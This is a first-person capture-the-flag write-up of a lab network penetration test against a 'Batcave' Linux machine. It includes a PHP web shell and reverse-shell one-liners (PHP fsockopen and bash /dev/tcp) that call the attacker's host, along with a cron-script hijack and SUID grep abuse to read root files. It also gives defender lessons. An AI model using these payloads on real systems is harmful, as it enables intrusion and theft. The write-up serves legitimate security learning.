# The Batcave Breach

- **Source URL:** https://medium.com/@momenrezkk90/the-batcave-breach-a-first-timers-journey-into-network-penetration-testing-d4b8ce514a77?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20251020053518/https://medium.com/@momenrezkk90/the-batcave-breach-a-first-timers-journey-into-network-penetration-testing-d4b8ce514a77
- **Fetched:** 2026-12-19
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/11284 (id 11284)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# ***The Batcave Breach: A First-Timer’s Journey into Network Penetration Testing***

**Author:** Moamen Rezk

**Challenge:** Network Penetration Testing CTF

**Result:** 5/6 Flags Captured

**Experience Level:** First Network Penetration CTF, One Day of Preparation

## 🎯 The Mission Briefing

Imagine standing at the gates of a digital fortress called “Batcave.” You’re given nothing but an IP address: `192.168.56.104`. Your mission? Find the hidden flags—digital treasures scattered throughout the system that prove you've successfully breached its defenses.

This wasn’t just any challenge. This was my first Capture The Flag competition, attempted with barely 24 hours of preparation. What followed was an exhilarating journey through the shadows of cybersecurity, where each flag represented not just a victory, but a lesson in how systems fail and how attackers think.

## 📊 Executive Summary

**Target Environment:**

- Hostname: `batcave-ops-svr.batcave.corp`
- IP Address: `192.168.56.104` (later `192.168.1.4`)
- Operating System: Linux
- Services: FTP, SSH, SMTP, Apache Web Server

**Attack Chain:**

1. Service discovery through network scanning
2. Credential compromise via brute force
3. Malicious file upload and web shell deployment
4. Remote code execution and reverse shell
5. Privilege escalation through cron job exploitation
6. Root access via SUID binary abuse

## 🚪 Flag 1: The Front Door Was Unlocked

## SPARK{FTP\_0P3N\_D33P3R\_TR34SUR3S\_AW41T\_PR3T3ND3R}

**The Story:**

Every great heist begins with reconnaissance. I needed to know what I was dealing with — what services were running, what doors might be open, what windows might be unlocked. In the digital world, we call this “enumeration.”

Think of it like casing a building before attempting entry. You walk around, noting every door, every window, every camera. In network penetration testing, we do the same thing, but with tools instead of our eyes.

## The Discovery Phase

I launched my first scan using Nmap, a tool that essentially knocks on every door of a computer and listens for responses:

`nmap -sV 192.168.56.104`
The results painted a picture:

- **Port 21 (FTP):** A file transfer service running vsftpd 3.0.5
- **Port 22 (SSH):** A secure remote access service
- **Port 25 (SMTP):** An email service
- **Port 80 (HTTP):** A web server running Apache

Four services, four potential entry points. I decided to start with FTP — it’s often the weakest link.

## The Anonymous Gambit

FTP servers sometimes have a peculiar configuration called “anonymous login.” It’s like having a guest account where anyone can walk in. I tried the most common credentials first:

```
ftp 192.168.56.104
Username: anonymous
Password: [blank]
```
**Access Denied.**

The anonymous door was locked. But where there’s a lock, there’s usually a key — you just have to find it.

## Breaking Through

This is where persistence meets strategy. I employed a technique called “brute forcing” — essentially trying many username and password combinations until one works. It’s like having a massive keyring and trying every key.

Using automated tools with wordlists of common credentials, I discovered:

```
Username: sysadmin
Password: A.K.A batman
```
The password made me smile. “A.K.A batman” for a server named “batcave”? Someone had a sense of humor, but poor security practices.

## The First Treasure

With valid credentials in hand, I logged into the FTP server:

```
ftp 192.168.56.104
# Logged in as sysadmin
ls
```
There it was — `flag1.txt` sitting in plain sight. I downloaded and opened it:

`SPARK{FTP_0P3N_D33P3R_TR34SUR3S_AW41T_PR3T3ND3R}`
**First flag captured.** But this was just the beginning.

**Steps:**

**The Vulnerability:** Weak credentials on a critical service. The password “A.K.A batman” was easily guessable and offered no complexity. In a real scenario, this would allow unauthorized access to potentially sensitive files.

## 🕸️ Flag 2: The Web of Deception

## SPARK{PHPSH3LL\_Y0U\_TH1NK\_TH4TS\_3N0UGH}

**The Story:**

With FTP access secured, I realized something crucial: I wasn’t just a visitor anymore — I had the keys to upload files. And when you can upload files to a web server, you’re not just reading the story; you’re writing it.

## Crafting the Weapon

I created a small PHP file — think of it as a digital skeleton key that could open any door once placed:

```
<?php
if(isset($_GET['c'])){
    system($_GET['c']);
}
?>
```
This innocent-looking code is extraordinarily dangerous. It creates a web page that executes any command I send it. If the normal website is a guided tour, this was my backstage pass.

## The Upload

Using the FTP credentials from Flag 1, I uploaded my malicious file to the public web directory:

```
curl --ftp-create-dirs -T web_exec.php \
  "ftp://sysadmin:A.K.A%20batman@192.168.1.4/public/web_exec.php"
```
The file was now sitting on the web server, waiting to be called.

## Discovering the Weakness

When I explored the website, I noticed something peculiar in the URL structure:

`http://192.168.1.4/?file=/public/web_exec.php`
The website was including files based on URL parameters — a vulnerability called Local File Inclusion (LFI). Imagine a library that brings you any book you ask for, no questions asked. I asked for my book:

`http://192.168.1.4/?file=/public/web_exec.php`
The website obliged. My command executor was now active.

## Taking Control

I could now run any command on the server through simple URL requests:

```
# List files in a directory
http://192.168.1.4/?file=/public/web_exec.php&c=ls -al
```
```
# Search for flag files
curl -sG --data-urlencode \
  "c=find / -type f -iname '*flag*' 2>/dev/null" \
  "http://192.168.1.4/?file=/public/web_exec.php"
```
But I wanted more than just command execution — I wanted a proper shell, a direct line to the server’s heart.

Result:

## The Reverse Shell

A reverse shell is like planting a phone inside a building that calls out to you, establishing a direct conversation. I prepared my listener:

`nc -lvnp 1337  # My computer waiting for the call`
Then triggered the connection from the target:

```
curl "http://192.168.1.4/?file=/public/web_exec.php&c=php -r \
'$sock=fsockopen(\"192.168.1.5\",1337);exec(\"/bin/sh -i\");'"
```
My terminal came alive. I now had an interactive shell on the target server.

## Claiming the Prize

With full command-line access, finding the second flag was straightforward:

```
find / -name "flag2.txt" 2>/dev/null
cat /path/to/flag2.txt
```
`SPARK{PHPSH3LL_Y0U_TH1NK_TH4TS_3N0UGH}`
Result:

1-

2-

**Second flag captured.** The question in the flag was prophetic — was this enough? Far from it.

**The Vulnerabilities:**

1. **FTP Write Access:** Ability to upload files to web-accessible directories
2. **Local File Inclusion:** Web application executing user-specified files
3. **No Input Validation:** No restrictions on file types or command execution

This combination turned a simple web server into a remote command terminal.

## ⏰ Flag 3: Time Is On My Side

## SPARK{CR0NJ0B\_T1CK\_T0CK\_CL1MB\_H1GH3R}

**The Story:**

I was inside the system, but only as a low-privileged web server user. It was like being in the lobby when the real treasures were on the upper floors. I needed to escalate my privileges.

## The Hunt for Automation

Linux systems often have automated tasks called “cron jobs” — scripts that run on schedules like clockwork. If I could hijack one of these scheduled tasks, I could piggyback on its permissions.

I searched for writable scripts:

`find /opt -type f -writable 2>/dev/null`
Jackpot: `/opt/scripts/backup.sh`

## The Misconfiguration

When I checked the permissions:

```
ls -l /opt/scripts/backup.sh
# -rwxrwxrwx (world-writable!)
```
This script was writable by everyone. It was like finding the combination to the safe written on a sticky note. But who ran this script? That was the key question.

Result:

## Setting the Trap

I replaced the backup script with my own code:

```
#!/bin/bash
bash -i >& /dev/tcp/192.168.1.5/1337 0>&1
```
This code, when executed, would open a reverse shell connection to my machine — but crucially, it would run as whatever user executed the script.

## The Wait

I set up my listener and triggered the script manually:

```
# On my machine
nc -lvnp 1337
```
```
# On the target
curl -sG --data-urlencode \
  "c=bash -c '/opt/scripts/backup.sh'" \
  "http://192.168.1.4/?file=/public/web_exec.php"
```
Step :

Within moments, I received a connection. I typed:

```
whoami
# opsadmin
```
Success! I was no longer the web server user — I was now `opsadmin`, a user with significantly more privileges.

## The Third Treasure

In the opsadmin home directory:

```
ls -la /home/opsadmin/
cat /home/opsadmin/user.txt
```
`SPARK{CR0NJ0B_T1CK_T0CK_CL1MB_H1GH3R}`
Result:

**Third flag captured.** The clock had ticked in my favor.

**The Vulnerability:** A world-writable script executed by a privileged user. This allowed privilege escalation through scheduled task hijacking — a common misconfiguration in Linux systems.

## 👑 Flag 4: The Crown Jewels

## SPARK{TH3\_CR0WN\_GR3PP3D\_BUT\_D4RKNESS\_R3MA1NS}

**The Story:**

As opsadmin, I had more access, but I wasn’t root — the supreme administrator. In Linux, root is king. Root sees all, controls all. I needed to find a way to the throne.

## The SUID Discovery

I searched for a special type of program called SUID binaries. These are programs that run with the permissions of their owner, not the person executing them. If a SUID program is owned by root, it runs as root when anyone executes it.

`find / -perm -4000 -type f 2>/dev/null`
Among the results: `/usr/local/bin/pgrep`

This caught my attention. The `pgrep` command normally finds processes by name—why would it need root privileges?

## The Investigation

```
ls -la /usr/local/bin/pgrep
# -rwsr-x---+ 1 root root
```
Result:

The ‘s’ in the permissions meant SUID. The binary was owned by root. And when I checked:

```
getfacl /usr/local/bin/pgrep
# user:opsadmin:r-x
```
I had permission to execute it!

## The Deception Revealed

I tried to test the program:

```
/usr/local/bin/pgrep --help
# Error: "unrecognized option '--helpfile'"
```
That error message didn’t come from `pgrep`—it came from `grep`. Someone had renamed the `grep` command to `pgrep` and given it SUID root permissions.

This was a catastrophic misconfiguration.

## The Exploitation

Here’s why this matters: `grep` searches text in files. With SUID root permissions, this `grep` could read ANY file on the system, including files that should be restricted to root.

I tested my theory:

`/usr/local/bin/pgrep '' /root/root.txt`
Result:

Translation:

- Run the disguised grep as root
- Search for empty pattern (matches everything)
- In the root flag file

The contents of `/root/root.txt` appeared on my screen:

`SPARK{TH3_CR0WN_GR3PP3D_BUT_D4RKNESS_R3MA1NS}`
**Fourth flag captured.** I had gripped the crown, but darkness indeed remained — one more flag eluded me.

**The Vulnerability:** SUID permissions on a text-reading utility. This allows any user with execute permission to read files they shouldn’t access, including system passwords, SSH keys, and configuration files containing secrets.

## 🔍 Flag 5: Total Information Dominance

## SPARK{J3NK1NS\_C0NTR0LS\_P0W3R\_S3CUR3\_0R\_L0ST}

**The Story:**

With the SUID grep vulnerability, I realized I could read any file — but I needed to know where to look. Instead of guessing, I would search the entire system systematically.

## The Systematic Search

I used the SUID grep to recursively search for all flags:

`/usr/local/bin/pgrep -r "SPARK{" / 2>/dev/null`
This command searched every file on the system for the pattern “SPARK{“ and displayed matches. It was like having X-ray vision for the entire server.

## Refining the Search

To see which files contained flags:

`/usr/local/bin/pgrep -rH "SPARK{" /var/www /opt /home 2>/dev/null`
The `-H` flag showed filenames alongside matches. Among the results: `flag4.txt` in an unexpected location.

## The Final Capture

`/usr/local/bin/pgrep '' /path/to/flag4.txt``SPARK{J3NK1NS_C0NTR0LS_P0W3R_S3CUR3_0R_L0ST}`
**Fifth flag captured.** The Jenkins reference in the flag suggested there was likely a Jenkins CI/CD server somewhere that I hadn’t fully explored — perhaps where the sixth flag resided.

Results:

**The Lesson:** The same vulnerability, exploited differently. This demonstrated the principle of “total information disclosure” — when an attacker can read any file, they can systematically enumerate and exfiltrate all sensitive data.

**⚠️Note:** After gaining flag number 5 and writing the report, I tried many times to get flag number 6. I noticed that the flag can also be obtained in the same way as flag number 5. Alhamdulillah, we learned from this opportunity.

## 🛠️ The Arsenal: Tools and Techniques

## Tools Employed

1. **Nmap** — Network reconnaissance and service discovery
2. **FTP Client** — Initial access vector
3. **cURL** — File uploads and HTTP request manipulation
4. **Netcat** — Reverse shell listener
5. **PHP** — Web shell creation for remote code execution
6. **Find** — File enumeration and permission discovery
7. **Grep (exploited)** — Unauthorized file reading
8. **linPEAS** — Linux privilege escalation enumeration

## Attack Methodology

The attack followed a classic penetration testing methodology:

**Phase 1: Reconnaissance**

- Service enumeration
- Version identification
- Attack surface mapping

**Phase 2: Initial Access**

- Credential brute forcing
- FTP authentication bypass

**Phase 3: Execution**

- Malicious file upload
- Web shell deployment
- Remote code execution

**Phase 4: Persistence**

- Reverse shell establishment
- Interactive command-line access

**Phase 5: Privilege Escalation**

- Horizontal escalation via cron job exploitation (web user → opsadmin)
- Vertical escalation via SUID binary abuse (opsadmin → root-level file access)

**Phase 6: Data Exfiltration**

- Systematic flag collection
- Complete filesystem enumeration

## 🛡️ Security Lessons: From Both Sides

## For Defenders

**1. Strong Authentication is Non-Negotiable**

- Passwords like “A.K.A batman” are trivially crackable
- Implement password complexity requirements
- Consider multi-factor authentication for all services
- Use password managers to generate and store strong credentials

**2. Principle of Least Privilege**

- The FTP user shouldn’t have write access to web directories
- Web servers should run with minimal permissions
- Separate concerns: file transfer and web hosting should be isolated

**3. Input Validation is Your Shield**

- Never trust user-supplied file paths
- Implement whitelist-based file inclusion (not blacklist)
- Validate and sanitize all user inputs
- Consider using a web application firewall (WAF)

**4. File Permission Auditing**

- No script should ever be world-writable (777 permissions)
- Regularly audit file permissions, especially in system directories
- Automated scripts should be owned and writable only by their executing user

**5. SUID Binary Minimalism**

- Audit all SUID binaries monthly
- Text manipulation tools (grep, sed, awk) should NEVER have SUID
- Remove unnecessary SUID bits
- Document why any SUID binary is required

**6. Defense in Depth**

- Single vulnerabilities were chained to achieve full compromise
- Multiple security layers would have stopped or slowed this attack
- Implement network segmentation, file integrity monitoring, and intrusion detection

**7. Security Monitoring**

- Failed FTP login attempts should trigger alerts
- Unusual file uploads should be logged and investigated
- Command execution through web shells often has distinctive patterns
- Reverse shells create unusual network connections

## For Aspiring Penetration Testers

**1. Methodology Over Tools**

- Follow a systematic approach: Enumerate, Exploit, Escalate
- Document everything as you progress
- Tools are helpers, not replacements for understanding

**2. Patience and Persistence**

- Not every path leads forward immediately
- Enumeration is never complete — there’s always more to discover
- Take breaks when stuck; fresh eyes see new possibilities

**3. Understand What You’re Exploiting**

- Don’t just run tools blindly
- Understand why a vulnerability exists
- Learn to chain smaller weaknesses into major compromises

**4. Practice Safely and Ethically**

- Only test systems you have explicit permission to attack
- CTF environments are perfect for learning
- Respect rules of engagement and legal boundaries

## 🎯 Reflection: A Beginner’s Journey

## The Statistics

- **Preparation Time:** 24 hours
- **Flags Captured:** 5 of 6
- **Success Rate:** 83%
- **Time Investment:** One intense day of learning and exploiting

## The Experience

Starting network penetration testing one day before attempting this CTF was ambitious, perhaps even reckless. But it taught me something valuable: cybersecurity is about curiosity, persistence, and systematic thinking more than accumulated knowledge.

Each flag represented a different class of vulnerability:

1. **Authentication failures** (weak passwords)
2. **Web application flaws** (LFI, RCE)
3. **Configuration errors** (writable cron jobs)
4. **Permission misconfigurations** (SUID binaries)
5. **Information disclosure** (unrestricted file reading)

The sixth flag remains uncaptured — likely requiring Jenkins exploitation or other techniques I hadn’t yet mastered. But 5 out of 6 flags in my first attempt felt like a victory.

## The Gratitude

Alhamdulillah — this journey was possible through:

- Excellent learning resources (special mention to the “How Hackers Gain Root Access | Linux Privilege Escalation” video) : [https://youtu.be/RFebj52xrLU?si=n-pn8olQ\_M2u6V7Z](https://youtu.be/RFebj52xrLU?si=n-pn8olQ_M2u6V7Z)
- Well-designed CTF challenges that mimic real-world scenarios
- The patience to read error messages and adapt strategies
- The excitement of discovery that kept me going

## The Future

This CTF wasn’t an ending — it was a beginning. Every vulnerability I exploited is a security lesson I’ll carry forward. Whether defending systems or testing them, understanding attack patterns is crucial.

The Batcave taught me that security isn’t about perfect defense — it’s about making attacks expensive, detectable, and hopefully unsuccessful. Every locked door, every validation check, every audit log is another obstacle for attackers.

## 🔗 Connect

**Author:** Moamen Rezk

**LinkedIn:** [MOAMEN REZK | LinkedIn](https://www.linkedin.com/in/momen-rezk/)

This writeup represents one person’s journey from a beginner in Network Penetration CTF player to CTF participant in 24 hours. Your journey will be different, but the principles remain: stay curious, stay ethical, and never stop learning.

## 📚 Appendix: Quick Reference

## Commands Used

```
# Reconnaissance
nmap -sV <target_ip>
```
\# FTP Access

ftp \<target\_ip># File Upload

curl --ftp-create-dirs -T file.php "ftp://user:pass@target/path/file.php"# Command Execution

curl -sG --data-urlencode "c=command" "http://target/?file=/path/exec.php"# Reverse Shell Listener

nc -lvnp \<port># SUID Binary Search

find / -perm -4000 -type f 2>/dev/null# Writable Files Search

find /opt -type f -writable 2>/dev/null# Flag Search

grep -r "SPARK{" /path 2>/dev/null

## Vulnerability Types Encountered

- **CWE-521:** Weak Password Requirements
- **CWE-434:** Unrestricted Upload of File with Dangerous Type
- **CWE-98:** Improper Control of Filename for Include/Require Statement in PHP Program (LFI)
- **CWE-78:** OS Command Injection
- **CWE-732:** Incorrect Permission Assignment for Critical Resource
- **CWE-250:** Execution with Unnecessary Privileges (SUID)

**Final Thoughts:**

Security is a journey of continuous learning. Today’s flags are tomorrow’s lessons. Whether you’re defending networks or testing them, understanding how systems break is fundamental to keeping them secure.

Stay curious. Stay ethical. Stay secure.

**End of Report**

Thank you. 👋
